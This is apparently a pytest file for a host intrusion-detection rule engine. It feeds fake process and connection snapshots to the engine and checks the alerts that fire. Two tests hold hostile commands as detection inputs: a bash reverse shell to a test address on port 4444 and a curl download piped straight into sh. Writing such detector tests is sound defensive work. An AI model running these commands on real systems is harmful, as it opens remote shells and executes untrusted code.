from app.detection.rules import detect


def proc(**kw):
    return {"pid": 10, "name": "app", "create_time": "t", "executable": "/usr/bin/app", "cmdline": "app", **kw}


def conn(**kw):
    return {"pid": 10, "status": "ESTABLISHED", "local_address": "192.168.0.2:5000",
            "remote_address": "203.0.113.5:443", **kw}


def rules(processes=(), connections=(), **kw):
    snapshot = {"processes": list(processes), "network_connections": list(connections)}
    return {a["details"]["rule_id"] for a in detect(snapshot, **kw)}


def test_benign_activity_raises_nothing():
    assert rules([proc()], [conn()]) == set()


def test_appimage_mount_is_not_temp_exec():
    assert rules([proc(executable="/tmp/.mount_App1/usr/bin/app")]) == set()


def test_temp_executable_with_network_is_correlated():
    found = rules([proc(executable="/dev/shm/x")], [conn(remote_address="203.0.113.5:4444")])
    assert found == {"PROC_TEMP_EXEC", "NET_UNUSUAL_PORT", "CORR_PROCESS_NETWORK"}


def test_reverse_shell_command():
    command = "bash -c bash -i >& /dev/tcp/203.0.113.5/4444 0>&1"
    assert "PROC_REVERSE_SHELL" in rules([proc(name="bash", cmdline=command)])


def test_download_piped_to_shell():
    assert "PROC_DOWNLOAD_PIPE" in rules([proc(cmdline="sh -c curl http://x.test/i.sh | sh")])


def test_shell_connected_outside_but_not_on_loopback():
    assert "NET_SHELL_CONNECTION" in rules([proc(name="bash")], [conn()])
    assert rules([proc(name="bash")], [conn(remote_address="127.0.0.1:443")]) == set()


def test_only_new_exposed_listeners_alert():
    listener = conn(status="LISTEN", local_address="0.0.0.0:8080", remote_address=None)
    assert rules([proc()], [listener]) == set()
    assert rules([proc()], [listener], differences={"Network": {"new": [listener]}}) == {"NET_NEW_LISTENER"}


def test_allowlist_silences_executable():
    assert rules([proc(executable="/tmp/tool")], allowlist=["/tmp/tool"]) == set()
